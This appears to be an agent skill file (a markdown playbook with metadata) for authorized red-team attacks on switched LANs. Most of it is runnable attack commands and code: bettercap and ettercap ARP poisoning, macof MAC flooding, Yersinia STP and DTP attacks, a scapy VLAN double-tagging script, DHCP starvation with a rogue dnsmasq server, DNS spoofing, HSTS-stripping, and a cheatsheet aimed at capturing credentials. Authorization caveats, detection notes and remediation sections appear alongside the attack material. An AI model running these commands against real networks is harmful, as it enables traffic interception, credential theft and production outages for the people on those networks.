---
name: godmode-network-attacks
description: "Layer 2 / Layer 3 attacks for authorized internal network and red-team engagements: ARP cache poisoning and man-in-the-middle, MAC/CAM table flooding, STP root hijacking, VLAN hopping (DTP switch spoofing and 802.1Q double tagging), DHCP starvation and rogue-DHCP, DNS spoofing, and the real-world limits of SSL/TLS stripping against HSTS/HTTP-2. Covers bettercap/ettercap/Responder/Yersinia/scapy workflows, traffic interception, credential capture, and pivoting from a switch port to intra-segment traffic. Load when you have a wired foothold (drop box, NAC bypass, rogue laptop) on a LAN and need to intercept, redirect, or escalate within the broadcast/switched domain."
version: "1.0.0"
last_verified: "2026-12-25"
category: network
surface: "Switched/routed LAN (Layer 2 / Layer 3)"
severity: high
difficulty: intermediate
triggers:
  - "arp spoofing"
  - "arp poisoning"
  - "man in the middle"
  - "mitm attack"
  - "vlan hopping"
  - "mac flooding"
  - "dhcp starvation"
  - "rogue dhcp"
  - "dns spoofing"
  - "layer 2 attack"
  - "bettercap"
  - "ettercap"
  - "ssl strip"
tags:
  - network
  - mitm
  - layer2
  - lan
  - interception
mitre:
  - T1557
  - T1557.002
  - T1557.003
  - T1040
  - T1498
  - T1200
cwe:
  - CWE-300
  - CWE-290
  - CWE-294
capec:
  - CAPEC-94
  - CAPEC-141
  - CAPEC-142
tools:
  - bettercap
  - ettercap
  - yersinia
  - responder
  - scapy
  - dnsmasq
  - macof
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-relay-poisoning
  - godmode-ipv6-attacks
authorization: required
sources:
  - title: "MITRE ATT&CK — Adversary-in-the-Middle (T1557)"
    url: "https://attack.mitre.org/techniques/T1557/"
    kind: standard
  - title: "MITRE ATT&CK — ARP Cache Poisoning (T1557.002)"
    url: "https://attack.mitre.org/techniques/T1557/002/"
    kind: standard
  - title: "MITRE ATT&CK — DHCP Spoofing (T1557.003)"
    url: "https://attack.mitre.org/techniques/T1557/003/"
    kind: standard
  - title: "bettercap documentation"
    url: "https://www.bettercap.org/"
    kind: tool
  - title: "Yersinia — Layer 2 attack framework"
    url: "https://github.com/tomac/yersinia"
    kind: tool
  - title: "Wikipedia — VLAN hopping (switch spoofing & double tagging)"
    url: "https://en.wikipedia.org/wiki/VLAN_hopping"
    kind: research
  - title: "HackTricks — Pentesting Network"
    url: "https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-network"
    kind: research
  - title: "NetworkLessons — VLAN hopping"
    url: "https://networklessons.com/switching/vlan-hopping"
    kind: blog
---

# Layer 2 / Layer 3 Network Attacks — Authorized Internal Testing

A switched LAN assumes the physical/data-link layer is trustworthy. Once you have a port — a drop box, a cracked NAC posture, a rogue laptop in a conference room, or a compromised VM on the segment — most of that trust is yours to abuse. L2/L3 attacks turn a passive foothold into an active position: you redirect traffic through yourself, capture credentials, poison name resolution, and reach VLANs you were never meant to touch. Modern targets fight back with dynamic ARP inspection, DHCP snooping, port security, TLS-everywhere, and HSTS — so the winning move is reconnaissance first, then the *quietest* technique that achieves the goal.

> **Authorization:** L2 attacks are disruptive by nature — ARP poisoning and rogue DHCP can black-hole production traffic, and MAC flooding can crash cheap switches. Only run these inside a written, authorized scope with agreed blast-radius limits and a rollback plan. Prefer surgical, bidirectional, short-lived MITM over segment-wide floods. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map the segment passively first** — sniff for a few minutes before you emit anything. Identify the gateway, DHCP/DNS servers, domain controllers, live hosts, VLAN tags, and switch chatter (CDP/LLDP/DTP/STP).
2. **Fingerprint the defenses** — is there DHCP snooping, DAI, port security, 802.1X? CDP/LLDP leaks switch model + mgmt VLAN; a `dynamic desirable`/`auto` port invites switch spoofing.
3. **Choose the minimum-noise primitive** — targeted ARP MITM between two hosts beats poisoning the whole subnet; name-resolution poisoning (`godmode-relay-poisoning`) is often quieter than ARP.
4. **Intercept** — insert yourself for the specific flow you need (a login, an SMB session, an API call), capture, and relay.
5. **Escalate / pivot** — VLAN hop to a juicier segment, capture creds to feed relay/cracking, or redirect DNS to your phishing/capture host.
6. **Prove impact safely** and tear down cleanly (restore ARP tables, stop rogue services).

---

## Reconnaissance & Surface Mapping

Listen before you touch anything. Passive recon is free and invisible.

```bash
# Passive discovery: who is on the wire, what services announce themselves
sudo tcpdump -i eth0 -nn -c 500                         # baseline chatter
sudo bettercap -iface eth0 -eval "net.probe off; net.recon on; events.stream on"
# Protocol leaks that hand you the topology:
#   CDP/LLDP -> switch model, mgmt IP, native/voice VLAN, port id
#   DTP      -> port is willing to trunk (switch-spoofing candidate)
#   STP      -> root bridge priority (root-hijack candidate)
#   DHCP     -> DHCP server IP, lease options, domain, DNS
sudo tcpdump -i eth0 -nn -v -s 1500 'ether[20:2]==0x2000'   # CDP
sudo tcpdump -i eth0 -nn 'udp port 67 or udp port 68'       # DHCP
```

Tools: `bettercap` (`net.show`), `netdiscover -p` (passive), `responder -A` (analyze-only, see `godmode-relay-poisoning`), Wireshark with the `cdp`/`lldp`/`dtp`/`stp` display filters.

Decision tree from recon:
- **DTP frames seen, your port negotiating** → try switch spoofing (VLAN hopping).
- **Single native VLAN on a trunk + you're on it** → double-tagging may reach other VLANs (one-way).
- **DHCP server unauthenticated, no snooping** → rogue DHCP / DHCP starvation viable.
- **STP with high root priority on an edge port** → STP root hijack can pull traffic through you.
- **Everything is TLS + HSTS preloaded** → don't waste time on SSL strip; pivot to relay/credential capture.

---

## Detection & Triage (is the attack even possible here?)

```bash
# Will the switch let me poison ARP? (DAI drops forged ARP; watch for your own replies vanishing)
sudo arping -c 3 <gateway_ip>            # baseline
# Is DHCP snooping on? Send a DISCOVER from a rogue MAC; a snooping switch drops rogue OFFERs.
# Is port security on? Flood a few MACs with macof and watch the port err-disable.
```

If a poison attempt makes *your own* connectivity drop or the port goes err-disabled, you've hit port security / DAI / BPDU guard — back off immediately and switch techniques. These protections also make your activity loud.

---

## Exploitation

### ARP cache poisoning + MITM (the workhorse)

ARP has no authentication: any host can claim any IP. Poison two victims so each thinks you are the other, forward between them, and read/modify the flow.

```bash
# bettercap — targeted, bidirectional, with IP forwarding handled for you
sudo bettercap -iface eth0
  > set arp.spoof.targets 10.0.0.50        # the client (NOT the whole /24 unless authorized)
  > set arp.spoof.internal true            # also intercept client<->client, not just gateway
  > set arp.spoof.fullduplex true          # poison both victim and gateway
  > arp.spoof on
  > net.sniff on                           # capture; add net.sniff.filter for scope
# ettercap equivalent (targeted MITM between client and gateway)
sudo ettercap -T -i eth0 -M arp:remote /10.0.0.50// /10.0.0.1//
```

Why targeted, not subnet-wide: poisoning the entire `/24` routes *all* traffic through one NIC — you become a bottleneck, drop packets, and light up every IDS. Name a specific client and the gateway.

Restore cleanly on exit (`arp.spoof off` / ettercap sends corrective ARP). Leaving stale poison causes an outage — a reportable mistake.

### MAC / CAM table flooding (fail-open sniffing)

Overflow the switch's MAC-address table so it "fails open" and floods frames out all ports (hub behavior), letting you sniff traffic not addressed to you. Only works on switches that fail-open and lack port security; many modern switches rate-limit or err-disable instead.

```bash
sudo macof -i eth0                        # dsniff suite; floods random src MACs
# then sniff the now-flooded traffic
sudo tcpdump -i eth0 -nn -w loot.pcap
```

This is **noisy and can crash low-end switches** — treat as a last resort, time-box it, and confirm the ROE permits it.

### STP root bridge hijack

Announce a superior BPDU (lowest priority) so the switch topology reconverges with *you* as root, pulling inter-switch traffic through your port.

```bash
sudo yersinia -G                          # GUI: STP -> "Claiming Root Role"
# or CLI
sudo yersinia stp -attack 4 -interface eth0
```

Mitigated by BPDU Guard / Root Guard (your port err-disables instantly). Check for BPDU Guard before trying.

### VLAN hopping

**Switch spoofing (DTP):** if your access port is `dynamic auto`/`dynamic desirable`, negotiate a trunk and you receive *all* VLANs.

```bash
sudo yersinia dtp -attack 1 -interface eth0     # enable trunking
# once trunked, create VLAN subinterfaces to reach target VLANs
sudo modprobe 8021q
sudo vconfig add eth0 20            # or: ip link add link eth0 name eth0.20 type vlan id 20
sudo dhclient eth0.20              # get an address on VLAN 20
```

**Double tagging (802.1Q):** craft a frame with an outer tag = the trunk's *native* VLAN and an inner tag = the target VLAN. The first switch strips the outer tag and forwards to the target VLAN. **Unidirectional** — you can send into the VLAN but replies don't come back — so it suits one-way payloads (e.g. triggering a callback), not interactive sessions.

```python
# scapy — double-tagged frame; attacker native VLAN=1, target VLAN=20
from scapy.all import Ether, Dot1Q, IP, ICMP, sendp
pkt = (Ether(dst="ff:ff:ff:ff:ff:ff")
       / Dot1Q(vlan=1)          # outer = native VLAN of the trunk (gets stripped)
       / Dot1Q(vlan=20)         # inner = target VLAN (survives)
       / IP(dst="10.0.20.5") / ICMP())
sendp(pkt, iface="eth0", count=3)
```

Double tagging only works when your access port sits in the *same* VLAN as the trunk's native VLAN, and success varies by switch platform (some Catalyst models reject tagged frames on access ports). Test, don't assume.

### DHCP starvation + rogue DHCP (becoming the gateway/DNS)

Exhaust the legitimate DHCP pool with spoofed requests, then answer as a rogue DHCP server handing out *your* IP as default gateway and DNS — a clean MITM for every new/renewing client, without touching ARP.

```bash
# 1. Starve the real pool (spoofed MAC per request)
sudo yersinia dhcp -attack 1 -interface eth0      # DISCOVER flood
# 2. Stand up a rogue server pointing clients at you for GW + DNS
sudo dnsmasq -d -i eth0 \
  --dhcp-range=10.0.0.150,10.0.0.200,12h \
  --dhcp-option=3,10.0.0.254 \        # option 3 = router -> your box
  --dhcp-option=6,10.0.0.254          # option 6 = DNS   -> your box
# enable forwarding so clients still reach the internet (stay stealthy)
sudo sysctl -w net.ipv4.ip_forward=1
```

Mitigated by **DHCP snooping** (trusted ports only). Rogue DHCP affects only clients that lease *after* you start — it does not reroute existing sessions, so pair with ARP poisoning if you need immediate coverage. (For the IPv6 equivalent, which is often unmitigated even in IPv4-snooped networks, see `godmode-ipv6-attacks`.)

### DNS spoofing

Once you're on-path (ARP/rogue-DHCP/rogue-DNS), forge DNS answers to redirect a name to your capture/phishing host.

```bash
# bettercap dns.spoof (requires an existing MITM position)
sudo bettercap -iface eth0 -eval \
 "set dns.spoof.domains intranet.corp.local; set dns.spoof.address 10.0.0.254; dns.spoof on; arp.spoof on"
```

DNSSEC validation, DoH/DoT clients, and pinned resolvers defeat this for those flows — confirm the target actually uses the LAN resolver.

### SSL/TLS stripping — the honest 2026 reality

Classic `sslstrip` downgraded HTTPS→HTTP by rewriting links on-path. Against modern targets it **mostly fails**:
- **HSTS** (especially preloaded domains baked into browsers) refuses plaintext — no strip possible.
- **HTTP/2 + TLS 1.3** and ubiquitous HTTPS leave little plaintext to rewrite.
- Browsers warn aggressively on downgrade.

Where it can still bite: first-visit to a non-preloaded domain over a fresh profile, internal apps served over HTTP, captive-portal flows, and misconfigured mixed-content sites. Treat SSL strip as a niche opportunity, not a default. More value today comes from capturing the (encrypted) session for offline analysis, harvesting NTLM/Kerberos material via relay (`godmode-relay-poisoning`), or intercepting non-HSTS internal services.

```bash
# bettercap's hstshijack caplet attempts strip + HSTS bypass tricks (dns rewrites to look-alike hosts)
sudo bettercap -iface eth0 -caplet hstshijack/hstshijack
```

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; refresh on every `last_verified` bump.

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| ongoing | **IPv6 rogue-DHCPv6/RA MITM (mitm6)** often bypasses IPv4-era defenses | Dual-stack Windows LANs | DHCP snooping/DAI rarely cover IPv6 — see `godmode-ipv6-attacks` (Fox-IT) |
| ongoing | **Name-resolution poisoning > ARP** for stealth | Windows segments | LLMNR/NBT-NS/mDNS poisoning avoids L2 noise — `godmode-relay-poisoning` (MITRE T1557.001) |
| ongoing | **bettercap caplets** (`hstshijack`, scripted ARP+DNS+sniff) | Modern LANs | Scriptable, lower-footprint MITM orchestration (bettercap docs) |
| legacy-but-live | **DTP switch spoofing & double tagging** still work on default/legacy configs | Unhardened Cisco/other switches | VLAN hopping persists where DTP auto and native-VLAN hygiene are absent (NetworkLessons) |

SSL strip is largely dead against HSTS-preloaded sites — do not report it as broadly exploitable without demonstrating a real downgrade.

---

## Proving Impact (Safe PoC)

- Capture a **single** authentication or credential you are authorized to collect (e.g. a test account logging into an internal HTTP app), redact it, and screenshot the pcap with timestamps.
- For VLAN hopping, prove reach with an ICMP echo or a banner grab from one host in the target VLAN — not a mass scan.
- For rogue DHCP/DNS, show one client receiving your option-3/6 values or resolving a name to your IP. Keep forwarding on so you cause no outage.
- Never leave poison in place: restore ARP, stop `dnsmasq`, disable IP forwarding. Document teardown in the report.

---

## Detection / Defender View

- **ARP poisoning:** multiple IP→MAC bindings flapping; gratuitous ARP bursts; a single MAC claiming many IPs. Dynamic ARP Inspection (DAI) logs and drops; `arpwatch`/XDR flag binding changes.
- **MAC flooding:** CAM table near capacity, rapid MAC learning, port security violations/err-disable events. SNMP `dot1dTpFdb` growth spikes.
- **STP attacks:** unexpected topology-change notifications, root-bridge changes, BPDU Guard err-disable events.
- **VLAN hopping:** DTP negotiation on access ports, unexpected trunk formation, frames with 802.1Q tags arriving on access ports.
- **Rogue DHCP:** two DHCP servers answering; DHCP snooping drops/logs on untrusted ports; clients with unexpected gateway/DNS.
- **DNS spoofing:** answers from the wrong source IP/TTL anomalies; mismatched responses vs. the authoritative resolver.
- **Hunt queries:** switch logs for `%PORT_SECURITY`, `%SPANTREE-2-ROOTGUARD`, `%DHCP_SNOOPING`, `%DAI`; NDR baselines for new MAC/IP bindings and bidirectional flow asymmetry.

## Remediation

- **Dynamic ARP Inspection (DAI)** bound to DHCP snooping bindings — kills ARP poisoning.
- **DHCP snooping** with trusted uplink ports only — kills rogue DHCP; add DHCPv6 Guard/RA Guard for IPv6.
- **Port security** (limit MAC count, sticky MACs, violation→shutdown) — kills MAC flooding.
- **BPDU Guard + Root Guard** on access/edge ports — kills STP hijack.
- **Disable DTP** (`switchport mode access`, `switchport nonegotiate`); set the **native VLAN to an unused VLAN** and tag it; prune VLANs on trunks — kills VLAN hopping.
- **802.1X / NAC** to authenticate ports; **encrypt everything** (TLS, SMB signing, LDAP channel binding); **HSTS preload** public domains.
- **Private VLANs / microsegmentation** to shrink the broadcast domain and blast radius.

## Engagement Cheatsheet

```bash
# 1. passive recon (no emissions)
sudo bettercap -iface eth0 -eval "net.probe off; net.recon on; events.stream on"
# 2. targeted ARP MITM (client <-> gateway only)
sudo bettercap -iface eth0 -eval "set arp.spoof.targets 10.0.0.50; set arp.spoof.fullduplex true; arp.spoof on; net.sniff on"
# 3. VLAN hop if DTP is open
sudo yersinia dtp -attack 1 -interface eth0 && sudo vconfig add eth0 20 && sudo dhclient eth0.20
# 4. rogue DHCP/DNS (stay forwarding)
sudo dnsmasq -d -i eth0 --dhcp-range=10.0.0.150,10.0.0.200,12h --dhcp-option=3,10.0.0.254 --dhcp-option=6,10.0.0.254
sudo sysctl -w net.ipv4.ip_forward=1
# 5. capture creds -> feed relay/cracking; THEN restore ARP and stop services
```

## Pitfalls & OPSEC

- Subnet-wide ARP poisoning causes outages and IDS alerts — go targeted and bidirectional.
- Forgetting IP forwarding black-holes your victim (instant, obvious outage). Enable it before poisoning.
- MAC flooding can brick cheap switches; confirm ROE and time-box it.
- Double tagging is one-way and platform-dependent — don't assume success; verify with a callback.
- SSL strip rarely works against HSTS — don't over-promise in the report.
- Always restore state on teardown (ARP tables, stop rogue DHCP/DNS, disable forwarding). Stale poison = production incident.
- IPv6 is the frequent blind spot; if IPv4 is well-defended, pivot to `godmode-ipv6-attacks`.

## Key References

- MITRE ATT&CK: T1557 (AiTM), T1557.002 (ARP poisoning), T1557.003 (DHCP spoofing), T1040 (sniffing), T1498 (NetDoS); CWE-300/290/294; CAPEC-94/141/142.
- bettercap — https://www.bettercap.org/
- Yersinia — https://github.com/tomac/yersinia
- Wikipedia — VLAN hopping — https://en.wikipedia.org/wiki/VLAN_hopping
- NetworkLessons — VLAN hopping — https://networklessons.com/switching/vlan-hopping
- HackTricks — Pentesting Network — https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-network
